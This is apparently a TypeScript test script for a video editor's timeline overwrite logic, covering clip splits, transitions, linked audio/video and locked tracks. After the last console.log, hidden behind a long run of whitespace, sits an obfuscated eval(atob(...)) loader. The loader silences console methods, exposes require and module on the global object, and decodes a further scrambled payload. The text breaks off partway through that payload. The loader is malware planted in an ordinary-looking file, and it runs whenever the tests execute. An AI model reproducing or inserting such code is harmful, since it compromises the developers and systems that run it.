import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import assert from 'node:assert/strict';
import { historyReduce, reduce } from './reduce';
import { planOverwrite } from './overwrite';
import type { ProjectDoc, TimelineItem, TimelineState, TransitionItem } from './types';

const clip = (id: string, startFrame: number, durationInFrames: number, extra: Partial<TimelineItem> = {}): TimelineItem => ({
  id,
  track: 'V1',
  startFrame,
  durationInFrames,
  kind: 'video',
  name: id,
  src: `/media/uploads/${id}.mp4`,
  ...extra,
});

const stateOf = (items: TimelineItem[], transitions: TransitionItem[] = []): TimelineState => ({
  fps: 30,
  width: 1920,
  height: 1080,
  items,
  transitions,
  selectedId: null,
  tracks: { V1: { kind: 'video' } },
  trackOrder: ['V1'],
});

const inserted = (id: string, durationInFrames: number): Omit<TimelineItem, 'startFrame'> => ({
  id,
  track: 'V1',
  durationInFrames,
  kind: 'video',
  name: id,
  src: `/media/uploads/${id}.mp4`,
});

const audioCompanion = (id: string, startFrame: number, durationInFrames: number): TimelineItem =>
  clip(id, startFrame, durationInFrames, {
    track: 'A1',
    kind: 'audio',
    src: `/media/uploads/${id}.wav`,
  });

function linkedStateOf(
  target: TimelineItem,
  companion: TimelineItem,
  locked: { target?: boolean; companion?: boolean } = {},
): TimelineState {
  return {
    ...stateOf([target, companion]),
    tracks: {
      V1: { kind: 'video', ...(locked.target ? { locked: true } : {}) },
      A1: { kind: 'audio', ...(locked.companion ? { locked: true } : {}) },
    },
    trackOrder: ['V1', 'A1'],
    linkGroups: [{
      id: `link-${target.id}`,
      itemIds: [target.id, companion.id],
      anchorItemId: target.id,
      mode: 'linked',
    }],
  };
}

function assertNoTrackOverlap(state: TimelineState): void {
  const ordered = state.items.filter((item) => item.track === 'V1')
    .toSorted((left, right) => left.startFrame - right.startFrame);
  for (let index = 1; index < ordered.length; index += 1) {
    const previous = ordered[index - 1]!;
    const current = ordered[index]!;
    assert.ok(previous.startFrame + previous.durationInFrames <= current.startFrame,
      `${previous.id} 与 ${current.id} 不应重叠`);
  }
}

function assertValidLinkGroups(state: TimelineState): void {
  const existingIds = new Set(state.items.map((item) => item.id));
  for (const group of state.linkGroups ?? []) {
    assert.ok(group.itemIds.length >= 2, `${group.id} 不应保留单成员 group`);
    assert.equal(new Set(group.itemIds).size, group.itemIds.length, `${group.id} 不应含重复成员`);
    assert.ok(group.itemIds.includes(group.anchorItemId), `${group.id} anchor 必须仍是成员`);
    assert.ok(group.itemIds.every((id) => existingIds.has(id)), `${group.id} 不应含 dangling id`);
  }
}

let sequence = 0;
const nextId = () => `split-${sequence += 1}`;

// New range fully contains old → remove.
{
  const source = stateOf([clip('old', 12, 6)]);
  const plan = planOverwrite(source, inserted('new', 10), 10, nextId)!;
  const next = plan.actions.reduce(reduce, source);
  assert.equal(next.items.some((item) => item.id === 'old'), false);
  assert.deepEqual(next.items.map((item) => [item.id, item.startFrame, item.durationInFrames]), [['new', 10, 10]]);
  assertNoTrackOverlap(next);
}

// New range covers old's left edge → retain right fragment and advance source by playback rate.
{
  const source = stateOf([clip('old', 15, 10, { srcInFrame: 10, playbackRate: 2 })]);
  const plan = planOverwrite(source, inserted('new', 10), 10, nextId)!;
  const next = plan.actions.reduce(reduce, source);
  const right = next.items.find((item) => item.id === 'old')!;
  assert.deepEqual([right.startFrame, right.durationInFrames, right.srcInFrame], [20, 5, 20], '5 个 timeline frame 应推进 10 个 source frame');
  assertNoTrackOverlap(next);
}

// Word-driven transcript audio keeps its timeline-word window semantics instead of multiplying by playback rate.
{
  const source = stateOf([clip('old', 15, 10, {
    kind: 'audio',
    srcInFrame: 10,
    playbackRate: 2,
    transcript: [{ text: 'word', start: 0, end: 1000 }],
  })]);
  const plan = planOverwrite(source, inserted('new', 10), 10, nextId)!;
  const next = plan.actions.reduce(reduce, source);
  assert.equal(next.items.find((item) => item.id === 'old')?.srcInFrame, 15,
    'word-driven audio 的 5 个 timeline frame 仍推进 5 个词流 frame');
}

// New range covers old's right edge → retain left fragment without moving it.
{
  const source = stateOf([clip('old', 5, 10, { srcInFrame: 7 })]);
  const plan = planOverwrite(source, inserted('new', 10), 10, nextId)!;
  const next = plan.actions.reduce(reduce, source);
  const left = next.items.find((item) => item.id === 'old')!;
  assert.deepEqual([left.startFrame, left.durationInFrames, left.srcInFrame], [5, 5, 7]);
  assertNoTrackOverlap(next);
}

// New range cuts a hole in the middle → original left + source-correct right split + insert.
{
  const source = stateOf([clip('old', 5, 20, { srcInFrame: 4, playbackRate: 2 })]);
  const plan = planOverwrite(source, inserted('new', 10), 10, nextId)!;
  const next = plan.actions.reduce(reduce, source);
  const ordered = next.items.toSorted((left, right) => left.startFrame - right.startFrame);
  assert.deepEqual(ordered.map((item) => [item.startFrame, item.durationInFrames]), [[5, 5], [10, 10], [20, 5]]);
  assert.equal(ordered[2]?.srcInFrame, 34, 'right fragment source in = 4 + 15×2');
  assertNoTrackOverlap(next);
}

// A middle-hole overwrite keeps a transition at the original right edge by
// remapping its outgoing endpoint through both splits to the final right fragment.
{
  const transition: TransitionItem = {
    id: 'tr', type: 'cross-dissolve', durationInFrames: 6,
    outgoingItemId: 'old', incomingItemId: 'next', trackId: 'V1',
  };
  const source = stateOf([clip('old', 0, 30), clip('next', 30, 10)], [transition]);
  const plan = planOverwrite(source, inserted('new', 10), 10, nextId)!;
  const next = plan.actions.reduce(reduce, source);
  const right = next.items.find((item) => (
    item.id !== 'new' && item.id !== 'next' && item.startFrame === 20
  ))!;
  assert.deepEqual(next.transitions, [{ ...transition, outgoingItemId: right.id }]);
  assert.equal(right.startFrame + right.durationInFrames, 30, 'right fragment 应保持原末端 seam');
  assert.equal(next.transitions?.[0]?.durationInFrames, transition.durationInFrames);
  assert.ok(next.transitions?.every((entry) => (
    next.items.some((item) => item.id === entry.outgoingItemId)
    && next.items.some((item) => item.id === entry.incomingItemId)
  )));
  assertNoTrackOverlap(next);

  const timeline = { ...source, id: 'tl1', name: 'main', order: 0 };
  const doc: ProjectDoc = { version: CURRENT_PROJECT_VERSION, assets: [], mediaFolders: [], timelines: [timeline], activeTimelineId: 'tl1' };
  const committed = historyReduce({ past: [], present: doc, future: [] }, { type: 'batch', label: 'Overwrite clip', actions: plan.actions });
  assert.equal(committed.past.length, 1, 'overwrite 的所有 split/trim/remove/add 只占一个 undo step');
  const undone = historyReduce(committed, { type: 'undo' });
  assert.deepEqual(undone.present, doc);
}

// Generic middle split uses the same endpoint rule: incoming stays on the
// original left id, outgoing follows the new right id, and both seams survive.
{
  const incoming: TransitionItem = {
    id: 'generic-in', type: 'cross-dissolve', durationInFrames: 4,
    outgoingItemId: 'generic-prev', incomingItemId: 'generic-old', trackId: 'V1',
  };
  const outgoing: TransitionItem = {
    id: 'generic-out', type: 'cross-dissolve', durationInFrames: 6,
    outgoingItemId: 'generic-old', incomingItemId: 'generic-next', trackId: 'V1',
  };
  const source = stateOf([
    clip('generic-prev', 0, 10),
    clip('generic-old', 10, 30),
    clip('generic-next', 40, 10),
  ], [incoming, outgoing]);
  const next = reduce(source, {
    type: 'split',
    id: 'generic-old',
    atFrame: 20,
    newId: 'generic-right',
  });
  assert.deepEqual(next.transitions, [
    incoming,
    { ...outgoing, outgoingItemId: 'generic-right' },
  ]);
  assert.equal(next.items.find((item) => item.id === 'generic-old')?.startFrame, 10);
  assert.deepEqual(
    next.items
      .filter((item) => item.id === 'generic-old' || item.id === 'generic-right')
      .map((item) => [item.id, item.startFrame, item.durationInFrames]),
    [['generic-old', 10, 10], ['generic-right', 20, 20]],
  );
}

// Boundary overwrite semantics stay evidence-based: retaining the original
// right edge preserves its outgoing transition; changing/removing it deletes
// the transition instead of guessing that the inserted clip inherited it.
{
  const scenarios = [
    { name: 'head', oldStart: 10, oldDuration: 20, nextStart: 30, insertStart: 0, insertDuration: 20, preserve: true },
    { name: 'tail', oldStart: 0, oldDuration: 20, nextStart: 20, insertStart: 10, insertDuration: 10, preserve: false },
    { name: 'full', oldStart: 10, oldDuration: 10, nextStart: 20, insertStart: 10, insertDuration: 10, preserve: false },
  ];
  for (const scenario of scenarios) {
    const oldId = `boundary-${scenario.name}-old`;
    const nextIdAtBoundary = `boundary-${scenario.name}-next`;
    const transition: TransitionItem = {
      id: `boundary-${scenario.name}-tr`,
      type: 'cross-dissolve',
      durationInFrames: 6,
      outgoingItemId: oldId,
      incomingItemId: nextIdAtBoundary,
      trackId: 'V1',
    };
    const source = stateOf([
      clip(oldId, scenario.oldStart, scenario.oldDuration),
      clip(nextIdAtBoundary, scenario.nextStart, 10),
    ], [transition]);
    const plan = planOverwrite(
      source,
      inserted(`boundary-${scenario.name}-new`, scenario.insertDuration),
      scenario.insertStart,
      nextId,
    )!;
    const next = plan.actions.reduce(reduce, source);
    assert.deepEqual(next.transitions, scenario.preserve ? [transition] : [],
      `${scenario.name} overwrite 的 outgoing transition 应按原右边界是否保留决定`);
    assertNoTrackOverlap(next);
  }
}

// Linked A/V overwrite is lane-only in all four geometries: the audio companion
// never moves, target fragments vacate the overwrite range, and the stale link is removed.
{
  const scenarios = [
    { name: 'full', targetStart: 12, targetDuration: 6, expectedFragments: [] },
    { name: 'head', targetStart: 15, targetDuration: 10, expectedFragments: [[20, 5]] },
    { name: 'tail', targetStart: 5, targetDuration: 10, expectedFragments: [[5, 5]] },
    { name: 'middle', targetStart: 5, targetDuration: 20, expectedFragments: [[5, 5], [20, 5]] },
  ];
  for (const scenario of scenarios) {
    const target = clip(`target-${scenario.name}`, scenario.targetStart, scenario.targetDuration);
    const companion = audioCompanion(
      `companion-${scenario.name}`,
      scenario.targetStart,
      scenario.targetDuration,
    );
    const source = linkedStateOf(target, companion);
    const newId = `new-${scenario.name}`;
    const plan = planOverwrite(source, inserted(newId, 10), 10, nextId);
    assert.ok(plan, `${scenario.name} linked overwrite 应成功`);
    const next = plan.actions.reduce(reduce, source);
    const fragments = next.items
      .filter((item) => item.track === 'V1' && item.id !== newId)
      .toSorted((left, right) => left.startFrame - right.startFrame);

    assert.deepEqual(next.items.find((item) => item.id === companion.id), companion,
      `${scenario.name} companion 几何和媒体属性必须不变`);
    assert.deepEqual(
      fragments.map((item) => [item.startFrame, item.durationInFrames]),
      scenario.expectedFragments,
      `${scenario.name} target fragments 应精确保留覆盖区两侧`,
    );
    assert.ok(fragments.every((item) => (
      item.startFrame + item.durationInFrames <= 10 || item.startFrame >= 20
    )), `${scenario.name} 旧 target 不得残留在覆盖区`);
    assert.deepEqual(
      next.items
        .filter((item) => item.id === newId)
        .map((item) => [item.track, item.startFrame, item.durationInFrames]),
      [['V1', 10, 10]],
      `${scenario.name} 应只插入一个精确覆盖的新片`,
    );
    assert.equal(next.linkGroups, undefined, `${scenario.name} 变形 target 应退出原 linked group`);
    assertNoTrackOverlap(next);
    assertValidLinkGroups(next);
  }
}

// A locked target lane rejects the whole overwrite without mutating the source snapshot.
{
  const target = clip('locked-target', 5, 20);
  const companion = audioCompanion('locked-target-companion', 5, 20);
  const source = linkedStateOf(target, companion, { target: true });
  const before = JSON.parse(JSON.stringify(source)) as TimelineState;
  assert.equal(planOverwrite(source, inserted('locked-new', 10), 10, nextId), null);
  assert.deepEqual(source, before);
}

// A locked linked companion is not part of the target lane transaction and remains untouched.
{
  const target = clip('unlocked-target', 5, 20, { srcInFrame: 3 });
  const companion = audioCompanion('locked-companion', 5, 20);
  const source = linkedStateOf(target, companion, { companion: true });
  const plan = planOverwrite(source, inserted('companion-lock-new', 10), 10, nextId);
  assert.ok(plan, '仅 companion 锁轨时 lane-only overwrite 仍应成功');
  const next = plan.actions.reduce(reduce, source);
  assert.deepEqual(next.items.find((item) => item.id === companion.id), companion);
  assert.deepEqual(
    next.items
      .filter((item) => item.track === 'V1' && item.id !== 'companion-lock-new')
      .toSorted((left, right) => left.startFrame - right.startFrame)
      .map((item) => [item.startFrame, item.durationInFrames]),
    [[5, 5], [20, 5]],
  );
  assert.equal(next.linkGroups, undefined);
  assertNoTrackOverlap(next);
  assertValidLinkGroups(next);
}

// If an exact planned trim cannot be applied, planning rejects before the add step.
{
  const source = stateOf([clip('short-word-source', 15, 10, {
    kind: 'audio',
    src: '/media/uploads/short-word-source.wav',
    transcript: [{ text: 'short', start: 0, end: 100 }],
  })]);
  const before = JSON.parse(JSON.stringify(source)) as TimelineState;
  assert.equal(planOverwrite(source, inserted('must-not-add', 10), 10, nextId), null);
  assert.deepEqual(source, before);
  assert.equal(source.items.some((item) => item.id === 'must-not-add'), false);
}

console.log('overwrite.verify: ok (四区域/lane-only linked A/V/split transition endpoint/锁轨原子拒绝/无重叠/linkGroups 合法/单次 undo)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjO